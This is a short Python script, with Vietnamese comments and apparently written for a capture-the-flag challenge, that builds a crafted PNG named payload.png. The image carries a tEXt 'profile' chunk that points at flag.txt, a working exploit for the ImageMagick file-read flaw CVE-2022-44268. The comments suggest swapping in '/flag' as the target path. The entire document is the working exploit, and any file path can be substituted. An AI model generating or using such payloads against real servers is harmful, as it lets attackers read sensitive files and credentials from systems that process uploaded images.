import zlib
import struct

def make_chunk(chunk_type, chunk_data):
    return struct.pack("!I", len(chunk_data)) + chunk_type + chunk_data + struct.pack("!I", zlib.crc32(chunk_type + chunk_data))

# Cấu trúc cơ bản của 1 file PNG
png = b'\x89PNG\r\n\x1a\n'

# Header: Ảnh 1x1 pixel, 8-bit, grayscale
ihdr = struct.pack("!IIBBBBB", 1, 1, 8, 0, 0, 0, 0)
png += make_chunk(b'IHDR', ihdr)

# Payload LFI: Khai thác CVE-2022-44268 đọc file flag.txt
file_to_read = b"flag.txt" # Đổi thành b"/flag" nếu cách này báo lỗi
png += make_chunk(b'tEXt', b'profile\x00' + file_to_read)

# IDAT: 1 pixel đen
png += make_chunk(b'IDAT', zlib.compress(b'\x00\x00'))
png += make_chunk(b'IEND', b'')

with open('payload.png', 'wb') as f:
    f.write(png)
    
print("Đã tạo thành công payload.png!")